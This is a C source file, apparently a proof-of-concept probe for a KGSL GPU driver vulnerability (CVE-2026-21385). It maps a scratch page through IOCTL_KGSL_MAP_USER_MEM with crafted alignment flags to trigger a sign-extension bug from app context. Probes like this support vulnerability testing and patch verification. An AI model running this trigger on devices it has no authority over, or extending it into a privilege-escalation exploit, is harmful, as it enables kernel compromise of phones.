#include <fcntl.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <unistd.h>

#define KGSL_IOC_TYPE 0x09
#define KGSL_MEMALIGN_SHIFT 16
#define KGSL_USER_MEM_TYPE_ADDR 0x00000002

struct kgsl_map_user_mem {
    int fd;
    unsigned long gpuaddr;
    size_t len;
    size_t offset;
    unsigned long hostptr;
    unsigned int memtype;
    unsigned int flags;
};

#define IOCTL_KGSL_MAP_USER_MEM \
    _IOWR(KGSL_IOC_TYPE, 0x15, struct kgsl_map_user_mem)

/*
 * CVE-2026-21385 diagnostic probe.
 *
 * Confirms the KGSL alignment sign-extension primitive from app context.
 * It only allocates a GPU mapping for a scratch user page; it does not
 * submit GPU commands or modify any kernel state beyond that mapping.
 */
static int probe_map(int fd, size_t size, unsigned int align_bits)
{
    void *user_mem = mmap(NULL, size, PROT_READ | PROT_WRITE,
                          MAP_PRIVATE | MAP_ANONYMOUS, -1, 0);
    if (user_mem == MAP_FAILED) {
        perror("kgsl_probe: mmap");
        return -1;
    }
    memset(user_mem, 0x41, size);

    struct kgsl_map_user_mem param;
    memset(&param, 0, sizeof(param));
    param.fd = -1;
    param.len = size;
    param.offset = 0;
    param.hostptr = (unsigned long)user_mem;
    param.memtype = KGSL_USER_MEM_TYPE_ADDR;
    param.flags = align_bits << KGSL_MEMALIGN_SHIFT;

    printf("kgsl_probe: align=%u flags=0x%x\n", align_bits, param.flags);
    int err = ioctl(fd, IOCTL_KGSL_MAP_USER_MEM, &param);
    if (err < 0) {
        perror("kgsl_probe: IOCTL_KGSL_MAP_USER_MEM");
        munmap(user_mem, size);
        return -1;
    }
    printf("kgsl_probe: gpuaddr=0x%lx len=0x%zx\n", param.gpuaddr, param.len);
    return 0;
}

int main(void)
{
    printf("kgsl_probe: CVE-2026-21385 KGSL alignment check\n");
    int fd = open("/dev/kgsl-3d0", O_RDWR);
    if (fd < 0) {
        perror("kgsl_probe: open /dev/kgsl-3d0");
        return 1;
    }

    int rc = probe_map(fd, 0x1000, 12);
    if (rc == 0)
        rc = probe_map(fd, 0x1000, 0x1f);
    if (rc == 0)
        rc = probe_map(fd, 0x1000, 24);

    close(fd);
    printf("kgsl_probe: %s\n", rc == 0 ? "completed" : "failed");
    return rc == 0 ? 0 : 1;
}
